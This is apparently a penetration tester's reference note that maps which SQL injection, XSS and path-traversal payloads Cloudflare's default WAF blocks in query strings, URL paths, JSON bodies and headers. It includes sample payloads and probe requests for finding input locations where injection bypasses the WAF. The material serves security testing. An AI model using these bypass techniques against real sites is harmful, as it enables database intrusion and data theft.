---
title: Cloudflare WAF filtering behavior map by input location
slug: cf-waf-behavior-map
tags: [cloudflare, waf, behavior, filtering, mapping]
date_learned: 2026-12-16
triggers:
  - cloudflare what gets blocked
  - cf waf rules
  - cloudflare filtering map
  - what cloudflare blocks
  - waf behavior
---

## What
Empirically tested map of Cloudflare's managed WAF ruleset behavior across
different HTTP input locations. Shows exactly what gets blocked (403) vs what
passes through to the application.

## Mechanism (why it works)
Cloudflare applies different inspection depth to different parts of the HTTP
request. Query strings receive the most aggressive filtering. URL path segments
and request bodies (especially JSON) receive lighter or no SQL/XSS inspection.

## When to use
- Planning injection testing against a Cloudflare-protected target
- Need to decide which input location to focus payload delivery on
- Debugging why a payload works in one location but not another

## The Map (empirically tested Dec 2026)

### Query String Parameters (`?key=value`)

| Pattern | Blocked? | Response |
|---------|----------|----------|
| Single quote `'` | No | 200 (passes) |
| `OR 1=1` | **Yes** | 403 |
| `AND 1=1` | **Yes** | 403 |
| `UNION SELECT` | **Yes** | 403 |
| `SELECT SLEEP(5)` | **Yes** | 403 |
| `WAITFOR DELAY` | **Yes** | 403 |
| `\|\|` with `=` | **Yes** | 403 |
| `/*!50000AND*/` (inline comment) | **Yes** | 403 |
| `<script>` | **Yes** | 403 |
| HTML tags with event handlers | **Yes** | 403 |
| `../` path traversal | **Yes** | 403 |
| `..%2f` encoded traversal | **Yes** | 400 |
| `....//` double traversal | **Yes** | 403 |
| Double-encoded quote `%2527` | No | 200 (literal `%27`) |

### URL Path Segments (`/path/{value}`)

| Pattern | Blocked? | Response |
|---------|----------|----------|
| Single quote `'` | No | Reaches app |
| `' OR 1=1-- -` | **No** | Reaches app (404 from app) |
| `';SELECT 1-- ` | **No** | Reaches app (404 from app) |
| `../` traversal | **Yes** | 403 |
| `..%2f` encoded | **Yes** | 400 |

### JSON POST Body (`Content-Type: application/json`)

| Pattern | Blocked? | Response |
|---------|----------|----------|
| `' OR 1=1-- -` in value | **No** | Reaches app |
| `UNION SELECT NULL` in value | **No** | Reaches app |
| SQL keywords in JSON strings | **No** | Reaches app |

### HTTP Headers

| Header | Payload | Blocked? |
|--------|---------|----------|
| Referer | URL with Collaborator domain | No |
| X-Forwarded-Host | Arbitrary domain | No |
| X-Forwarded-For | 127.0.0.1 | No |

### Summary Table

| Input Location | SQL Keywords | HTML/XSS Tags | Path Traversal |
|---------------|-------------|---------------|----------------|
| Query params | **BLOCKED** | **BLOCKED** | **BLOCKED** |
| URL path | **ALLOWED** | Untested | **BLOCKED** |
| JSON body | **ALLOWED** | Untested | N/A |
| Headers | N/A | N/A | N/A |

## Steps / Commands / Code
```bash
# Step 1: Profile the WAF — send known-blocked payload in each location:
# Query param:
GET /page?test=1' OR 1=1-- -     # Expect 403

# URL path:
GET /page/1' OR 1=1-- -          # Expect non-403 (reached app)

# JSON body:
POST /endpoint
Content-Type: application/json
{"field":"1' OR 1=1-- -"}        # Expect non-403 (reached app)

# Step 2: If query param → 403 but path → non-403:
#   Focus injection testing on URL path segments
# Step 3: If JSON body → non-403:
#   Focus injection testing on POST body fields (may need CSRF token)
```

## Gotchas & detection/OPSEC notes
- This map reflects Cloudflare's **default managed ruleset** as of Dec 2026.
  Custom WAF rules or Cloudflare Enterprise features may change behavior.
- The "Security Level" setting (Under Attack, High, Medium, Low, Off) affects
  challenge behavior but not the managed WAF rules.
- Cloudflare's ML-based detection may adapt over time — these results are a
  snapshot, not permanent.
- Always re-verify the behavior map at the start of each engagement.
- Even when a payload reaches the app, the app's own defenses (ORM, encoding,
  validation) are the final protection layer.

## Related
- [[cf-waf-sqli-path-bypass]] (detailed SQLi path bypass)
- [[cf-waf-bypass-payloads]] (full payload catalog)
- [[cf-waf-header-spoof]] (header-based bypass)
- [[cf-origin-ip-discovery]] (bypass WAF entirely via direct origin connection)
